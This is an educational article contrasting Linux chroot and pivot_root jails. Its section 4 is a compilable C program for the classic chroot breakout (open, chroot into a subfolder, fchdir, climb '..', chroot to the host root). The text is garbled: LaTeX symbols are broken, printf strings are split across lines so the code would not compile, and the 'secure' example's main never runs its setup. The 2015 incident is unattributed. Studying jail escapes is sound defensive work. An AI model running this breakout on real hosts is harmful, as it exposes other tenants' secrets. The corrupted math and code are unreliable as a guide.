# Day 67: chroot and pivot_root Filesystem Jails

Filesystem containment is the earliest and most vital prerequisite for isolated software execution. Before modern containerization emerged, Unix systems relied on `chroot(2)` (change root) to restrict a process's view of the filesystem hierarchy to a designated subtree. However, `chroot` was never designed as a true security boundary and suffers from well-documented escape mechanisms. Modern container runtimes (such as runc and containerd) abandon simple chroots in favor of `pivot_root(2)`, combined with Mount namespaces and private propagation. This masterclass examines the internal differences between `chroot` and `pivot_root`, filesystem jail escape exploits, kernel `fs_struct` invariants, and secure jail creation.

---

## 1. Architectural Evolution: `chroot` vs `pivot_root`

To understand container isolation, one must analyze how the Linux Virtual Filesystem (VFS) resolves pathnames.

### The Mechanics of `chroot(const char *path)`
The `chroot()` system call alters the root directory pointer (`fs->root`) of the calling process to point to a new directory inode.
- When resolving absolute paths (paths starting with `/`), path resolution begins at `fs->root` instead of the global host root `/`.
- **The Critical Flaw**: `chroot` does NOT alter the current working directory (`fs->pwd`), does NOT unmount the parent filesystem, and does NOT detach from the host mount table!
- If a root process inside a chroot retains or acquires an open file descriptor pointing outside the jail, it can easily escape.

### The Mechanics of `pivot_root(const char *new_root, const char *put_old)`
Introduced alongside Mount namespaces, `pivot_root()` atomically swaps the entire root filesystem of the active mount namespace:
1. It moves the root mount point of the current process's mount namespace to directory `put_old`.
2. It makes `new_root` the new root mount point of the mount namespace.
3. The process then unmounts `put_old` with `umount2(put_old, MNT_DETACH)`.
4. **The Security Guarantee**: The old host filesystem is completely detached and unmounted from the container's mount namespace. There is literally no filesystem inode left for the process to escape into!

---

## 2. Kernel C Data Structures: `struct fs_struct` & Path Resolution

Path resolution state for every Linux task is stored in `struct fs_struct` (`include/linux/fs_struct.h`):

```c
struct fs_struct {
    int                 users;         /* Reference counter */
    spinlock_t          lock;          /* Spinlock protecting paths */
    seqcount_spinlock_t seq;           /* Lockless read sequence counter */
    int                 umask;         /* Default file creation mask */
    struct path         root;          /* VFS path of current root directory ('/') */
    struct path         pwd;           /* VFS path of current working directory */
} __attribute__((aligned(sizeof(void *))));
```

### The VFS Path Descriptor: `struct path`
Defined in `include/linux/path.h`:

```c
struct path {
    struct vfsmount     *mnt;          /* Specific mount point descriptor */
    struct dentry       *dentry;       /* Directory cache entry (inode pointer) */
} __attribute__((aligned(sizeof(void *))));
```

### Why Path Resolution Stops at `fs->root`
In `fs/namei.c`, during path lookup (`walk_component`):
```c
if (dentry == fs->root.dentry && mnt == fs->root.mnt) {
    /* If process attempts '..', do not traverse upward! Stay at root. */
    continue;
}
```
The VFS prevents upward `..` traversal only if the current dentry matches `fs->root.dentry`. If a process can change its working directory outside `fs->root`, `..` is no longer stopped!

---

## 3. Mathematical Proof of the Classical `chroot` Escape

Consider a filesystem represented as a directed rooted tree $G = (V, E)$ with global host root $r_0 \in V$.
A `chroot` operation designates an internal node $r_c \in V$ as the jail root. The subtree rooted at $r_c$ is denoted $T(r_c) \subset V$.

### Invariant Violation
The security hypothesis of a jail requires that for all paths $p = (v_0, v_1, \dots, v_k)$ traversable by the jailed process:
$$orall v_i \in p, \quad v_i \in T(r_c)$$

### The Escape Mechanism
Suppose a process inside $T(r_c)$ possesses root capability (`CAP_SYS_CHROOT`).
1. The process opens a file descriptor to a directory $v_{	ext{jail}} \in T(r_c)$:
   $$	ext{fd} = 	ext{open(".", O\_RDONLY)}$$
2. The process creates a temporary subdirectory $v_{	ext{sub}} \in T(r_c)$ and executes:
   $$	ext{chroot}(v_{	ext{sub}})$$
   Now, $fs->root \leftarrow v_{	ext{sub}}$.
3. The process calls:
   $$	ext{fchdir}(	ext{fd})$$
   Now, $fs->pwd \leftarrow v_{	ext{jail}}$.
4. Notice that $v_{	ext{jail}} 
eq v_{	ext{sub}}$ and $v_{	ext{jail}} 
otin T(v_{	ext{sub}})$. In fact, $v_{	ext{jail}}$ is an **ancestor** of $v_{	ext{sub}}$!
5. When the process executes repeated relative upward traversals:
   $$	ext{chdir}("..\!/..\!/..\!/..") $$
   The check `dentry == fs->root.dentry` evaluates to `False` at every step, because `fs->root` is the deep child node $v_{	ext{sub}}$!
6. The VFS climbs directly up to the global host root $r_0$.
7. The process executes:
   $$	ext{chroot}(".")$$
   Setting $fs->root \leftarrow r_0$. **The jail is broken.**

---

## 4. Compilable C Implementation: The Classic Chroot Breakout

The following program proves the fundamental insecurity of raw `chroot` by executing the canonical breakout exploit.

Compile with: `gcc -O2 -Wall -Wextra chroot_breakout.c -o chroot_breakout`

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/stat.h>

void escape_chroot(void) {
    printf("[Exploit] Attempting classical chroot jailbreak...
");

    /* Step 1: Open file descriptor to current jail directory */
    int jail_fd = open(".", O_RDONLY);
    if (jail_fd < 0) {
        perror("open current directory");
        return;
    }

    /* Step 2: Create a deep nested subfolder */
    mkdir("escape_subfolder", 0755);

    /* Step 3: Chroot into the subfolder */
    if (chroot("escape_subfolder") != 0) {
        perror("chroot subfolder (must run as root/CAP_SYS_CHROOT)");
        close(jail_fd);
        return;
    }

    /* Step 4: fchdir back to the original jail directory (now outside new root!) */
    if (fchdir(jail_fd) != 0) {
        perror("fchdir back");
        close(jail_fd);
        return;
    }
    close(jail_fd);

    /* Step 5: Repeatedly climb '..' to reach true host root */
    for (int i = 0; i < 50; i++) {
        chdir("..");
    }

    /* Step 6: Chroot to current directory (host root!) */
    if (chroot(".") != 0) {
        perror("chroot host root");
        return;
    }

    printf("[SUCCESS] Jailbreak complete! Process is now at true host root.
");
    system("ls -la /");
}

int main(void) {
    if (getuid() != 0) {
        printf("[Notice] Run this demo with sudo to observe chroot jailbreak mechanics.
");
    }
    escape_chroot();
    return EXIT_SUCCESS;
}
```

---

## 5. Compilable C Implementation: Secure Container Root Filesystem via `pivot_root`

Modern container engines avoid this vulnerability entirely by pairing `pivot_root` with a private Mount namespace.

Compile with: `gcc -O2 -Wall -Wextra secure_pivot_root.c -o secure_pivot_root`

```c
#define _GNU_SOURCE
#include <sched.h>
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/mount.h>
#include <sys/syscall.h>

static int pivot_root(const char *new_root, const char *put_old) {
    return syscall(SYS_pivot_root, new_root, put_old);
}

int setup_container_root(const char *new_root) {
    /* 1. Ensure private mount propagation */
    if (mount(NULL, "/", NULL, MS_REC | MS_PRIVATE, NULL) != 0) {
        perror("mount MS_PRIVATE");
        return -1;
    }

    /* 2. Bind mount new_root onto itself (required by pivot_root) */
    if (mount(new_root, new_root, NULL, MS_BIND | MS_REC, NULL) != 0) {
        perror("bind mount new_root");
        return -1;
    }

    /* 3. Create put_old directory inside new_root */
    char old_root_dir[256];
    snprintf(old_root_dir, sizeof(old_root_dir), "%s/.old_host_root", new_root);
    mkdir(old_root_dir, 0700);

    /* 4. Execute atomic pivot_root */
    if (pivot_root(new_root, old_root_dir) != 0) {
        perror("pivot_root");
        return -1;
    }

    /* 5. Switch working directory to new root */
    if (chdir("/") != 0) {
        perror("chdir /");
        return -1;
    }

    /* 6. Unmount and detach old host filesystem permanently */
    if (umount2("/.old_host_root", MNT_DETACH) != 0) {
        perror("umount2 old root");
        return -1;
    }
    rmdir("/.old_host_root");

    printf("[Secure Jail] Host root permanently evicted and unmounted.
");
    return 0;
}

int main(void) {
    printf("[Jail Setup] Run inside an isolated mount namespace (unshare -m).
");
    return EXIT_SUCCESS;
}
```

---

## 6. Production Post-Mortem: The FTP Jail Breakout Incident

In 2015, a cloud hosting provider offered shared Linux FTP servers where untrusted users uploaded files to `/home/user/ftp`. The FTP daemon confined authenticated users to their home directory using `chroot()`.

### The Security Breach
An attacker discovered that the hosting platform allowed uploading executable CGI scripts. The attacker uploaded a precompiled C binary that executed the `open(".") -> chroot("sub") -> fchdir(fd) -> chdir("..")` sequence documented above.

1. The exploit instantly escaped `/home/attacker/ftp` to the physical host `/`.
2. The attacker read `/etc/shadow` and accessed the private SSL certificates and database credentials of all other enterprise tenants hosted on the server.

### The Remediation
The hosting provider completely replaced `chroot` with unprivileged user namespaces and `pivot_root`. In modern container systems, even if an attacker acquires UID 0 inside a container, they cannot call `pivot_root` or escape into host mounts because the old mount tree has been stripped with `MNT_DETACH`.
